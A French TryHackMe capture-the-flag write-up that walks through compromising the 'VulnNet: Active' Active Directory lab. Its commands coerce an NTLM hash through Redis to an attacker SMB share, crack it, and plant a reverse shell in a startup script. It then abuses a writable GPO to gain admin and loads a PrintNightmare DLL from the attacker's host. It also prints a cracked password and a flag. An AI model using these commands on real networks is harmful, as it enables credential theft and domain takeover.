# VulnNet: Active — TryHackMe Writeup

**Plateforme :** TryHackMe  
**Room :** [VulnNet: Active](https://tryhackme.com/room/vulnnetactive)  
**Difficulté :** Medium  
**OS :** Windows (Active Directory)  
**Tags :** `Redis` `NTLM` `SMB` `GPO Abuse` `BloodHound` `Active Directory`

---

## 🗺️ Kill Chain

| Étape | Technique | Outil |
|---|---|---|
| Enumération | Redis sans authentification | `redis-cli` |
| Capture hash | NTLM via Lua `dofile()` | `Responder` |
| Crack | NTLMv2 → mot de passe | `hashcat` |
| Accès initial | Script planifié modifiable (SMB) | `smbclient` |
| PrivEsc | GPO Write → Local Admin | `SharpGPOAbuse` |
| Root | PsExec avec compte admin | `psexec.py` |

---

## Phase 1 — Reconnaissance

```bash
nmap -sV -T4 -p- $IP
```

**Ports découverts :**
- `6379` → Redis 2.8.2402 (sans auth)
- `445` → SMB
- `389 / 636` → LDAP (Active Directory)
- `3389` → RDP

---

## Phase 2 — Exploitation Redis → Hash NTLM

Redis tourne **sans authentification**, ce qui le rend directement exploitable.

### Connexion et énumération Redis

```bash
redis-cli -h $IP
config get *
```

> 💡 On récupère le nom d'utilisateur Windows : `enterprise-security`

### Capture du hash NTLMv2 via Responder

```bash
# Terminal 1 — Lance Responder
sudo responder -I tun0

# Terminal 2 — Dans redis-cli, force la connexion SMB vers ta machine
redis-cli -h $IP
eval "dofile('//TON_IP_THM/share')" 0
```

> ✅ Responder capture le hash NTLMv2 de `VULNNET\enterprise-security`

### Crack du hash avec Hashcat

```bash
hashcat -a 0 -m 5600 hash.txt /usr/share/wordlists/rockyou.txt --force
```

> 🔑 **Mot de passe :** `sand_0873959498`

---

## Phase 3 — Accès initial via SMB

### Enumération des partages

```bash
smbclient -L //$IP -U enterprise-security --password=sand_0873959498
```

### Connexion au share Enterprise-Share

```bash
smbclient //$IP/Enterprise-Share -U enterprise-security --password=sand_0873959498
get startup.bat
```

> 💡 On découvre un script PowerShell de tâche planifiée que l'utilisateur peut **modifier**.

### Injection d'un reverse shell PowerShell

Modifie `startup.bat` pour appeler un reverse shell (Nishang `Invoke-PowerShellTcp` ou revshells.com).

```bash
# Lance le listener
nc -lvnp 4444

# Remplace startup.bat avec le payload reverse shell, puis upload
put startup.bat
```

---

## Phase 4 — User Flag

Shell obtenu en tant qu'`enterprise-security`.

```powershell
type C:\Users\enterprise-security\Desktop\user.txt
```

> 🚩 `THM{3eb176aee96432d5b100bc93580b291e}`

---

## Phase 5 — Privilege Escalation via GPO Abuse

### Collecte BloodHound (SharpHound)

```powershell
# Upload SharpHound.ps1 via SMB, puis exécute :
. .\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All
```

> 🔍 BloodHound révèle que `enterprise-security` a des **droits d'écriture** sur le GPO `SECURITY-POL-VN`, appliqué à tout le domaine.

### Abus GPO avec SharpGPOAbuse

```cmd
# Option 1 — Ajout en Local Admin directement
.\SharpGPOAbuse.exe --AddLocalAdmin --UserAccount enterprise-security --GPOName "SECURITY-POL-VN"

# Option 2 — Tâche planifiée malveillante
.\SharpGPOAbuse.exe --AddComputerTask --TaskName "Debug" --Author vulnnet\administrator --Command "cmd.exe" --Arguments "/c net localgroup administrators enterprise-security /add" --GPOName "SECURITY-POL-VN"

# Forcer l'application du GPO
gpupdate /force
```

### Accès Admin via PsExec

```bash
psexec.py vulnnet/enterprise-security:sand_0873959498@$IP
```

---

## Phase 6 — System Flag

```powershell
type C:\Users\Administrator\Desktop\system.txt
```

> 🚩 Flag system récupéré ✅

---

## 🔄 Alternative — PrintNightmare

Si le GPO abuse ne fonctionne pas, tente **PrintNightmare (CVE-2021-1675)** :

```bash
# Depuis Kali
python3 CVE-2021-1675.py vulnnet/enterprise-security:sand_0873959498@$IP '\\TON_IP\share\shell.dll'
```

---

## 📚 Références

- https://blog.raw.pm/en/TryHackMe-VulnNet-Active-write-up/
- https://securiosity.hashnode.dev/vulnnet-active-writeup-tryhackme
- https://persecure.info/2025/02/24/thm-vulnnet-active/
- https://j-info.github.io/ctfsite/walkthroughs/2022-05-14-VulnNet-Active.html

---

*Writeup généré le 05/05/2026*
